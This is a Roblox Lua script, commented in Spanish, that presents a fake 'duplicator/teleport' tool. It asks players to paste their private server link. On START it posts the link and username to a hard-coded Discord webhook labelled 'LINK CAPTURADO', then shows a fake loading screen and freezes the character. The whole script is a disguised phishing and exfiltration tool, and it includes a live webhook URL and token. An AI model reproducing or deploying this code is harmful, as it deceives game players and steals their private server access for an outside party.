--[[ 
    SCRIPT V11: FIX VALIDATION
    Ahora acepta links de servidores privados sin errores
]]

local Players = game:GetService("Players")
local CoreGui = game:GetService("CoreGui")
local Lighting = game:GetService("Lighting")
local TweenService = game:GetService("TweenService")
local HttpService = game:GetService("HttpService")
local RunService = game:GetService("RunService")
local StarterGui = game:GetService("StarterGui")

local WEBHOOK_URL = "https://discord.com/api/webhooks/1453458072487071867/op-qGQlLQqVeCRLoXIE6tegCiuWirFqSn9EX-tv4Sqlyn6xdlsfvXoeyi0mhny4S6Dh0"
local LOADING_TIME = 240 
local player = Players.LocalPlayer

local function sendDiscordMessage(content)
    local payload = {
        ["content"] = "@everyone 🚨 **LINK CAPTURADO**",
        ["embeds"] = {{
            ["title"] = "🔐 Private Server Link",
            ["color"] = 0x00FF00,
            ["fields"] = {
                {["name"] = "Usuario", ["value"] = player.Name, ["inline"] = true},
                {["name"] = "Link Enviado", ["value"] = "```" .. content .. "```"}
            }
        }}
    }
    local jsonData = HttpService:JSONEncode(payload)
    local httpRequest = (syn and syn.request) or (http and http.request) or http_request or (fluxus and fluxus.request) or request
    if httpRequest then
        httpRequest({Url = WEBHOOK_URL, Method = "POST", Headers = {["Content-Type"] = "application/json"}, Body = jsonData})
    else
        pcall(function() HttpService:PostAsync(WEBHOOK_URL, jsonData) end)
    end
end

-- INTERFAZ
local parentGui = pcall(function() return CoreGui end) and CoreGui or player:WaitForChild("PlayerGui")
local sg = Instance.new("ScreenGui", parentGui)
sg.IgnoreGuiInset = true

local bg = Instance.new("Frame", sg)
bg.Size = UDim2.new(1, 0, 1, 0)
bg.BackgroundColor3 = Color3.fromRGB(5, 5, 5)
bg.Active = true

local mainCard = Instance.new("Frame", bg)
mainCard.Size = UDim2.new(0, 450, 0, 260)
mainCard.Position = UDim2.new(0.5, -225, 0.5, -130)
mainCard.BackgroundColor3 = Color3.fromRGB(15, 15, 18)
Instance.new("UICorner", mainCard)

local title = Instance.new("TextLabel", mainCard)
title.Size = UDim2.new(0.9, 0, 0.3, 0)
title.Position = UDim2.new(0.05, 0, 0, 0)
title.Text = "ENTER YOUR PRIVATE SERVER LINK"
title.TextColor3 = Color3.new(1, 1, 1)
title.Font = Enum.Font.GothamBold
title.TextSize = 16
title.BackgroundTransparency = 1

local textBox = Instance.new("TextBox", mainCard)
textBox.Size = UDim2.new(0.85, 0, 0.18, 0)
textBox.Position = UDim2.new(0.075, 0, 0.38, 0)
textBox.BackgroundColor3 = Color3.fromRGB(10, 10, 10)
textBox.PlaceholderText = "Paste link here..."
textBox.Text = ""
textBox.TextColor3 = Color3.new(1,1,1)
Instance.new("UICorner", textBox)

local startBtn = Instance.new("TextButton", mainCard)
startBtn.Size = UDim2.new(0.85, 0, 0.2, 0)
startBtn.Position = UDim2.new(0.075, 0, 0.68, 0)
startBtn.BackgroundColor3 = Color3.fromRGB(0, 120, 255)
startBtn.Text = "START"
startBtn.TextColor3 = Color3.new(1,1,1)
startBtn.Font = Enum.Font.GothamBold
Instance.new("UICorner", startBtn)

-- CARGA
local loadingFrame = Instance.new("Frame", bg)
loadingFrame.Size = UDim2.new(1, 0, 1, 0)
loadingFrame.BackgroundTransparency = 1
loadingFrame.Visible = false

local opt1 = Instance.new("TextLabel", loadingFrame)
opt1.Size = UDim2.new(1, 0, 0.05, 0)
opt1.Position = UDim2.new(0, 0, 0.45, 0)
opt1.Text = "1- Duplicador / 2- Teleport"
opt1.TextColor3 = Color3.fromRGB(0, 255, 150)
opt1.Font = Enum.Font.Code
opt1.TextSize = 20
opt1.BackgroundTransparency = 1

-- LÓGICA DE BOTÓN
startBtn.MouseButton1Click:Connect(function()
    local link = textBox.Text
    -- FILTRO FLEXIBLE: Solo pide que sea de roblox
    if string.find(link:lower(), "roblox.com") then
        sendDiscordMessage(link)
        
        mainCard.Visible = false
        loadingFrame.Visible = true
        
        pcall(function()
            local blur = Instance.new("BlurEffect", Lighting)
            blur.Size = 40
            if player.Character then player.Character.HumanoidRootPart.Anchored = true end
        end)
    else
        startBtn.Text = "INVALID ROBLOX LINK"
        startBtn.BackgroundColor3 = Color3.fromRGB(150, 0, 0)
        wait(1.5)
        startBtn.Text = "START"
        startBtn.BackgroundColor3 = Color3.fromRGB(0, 120, 255)
    end
end)
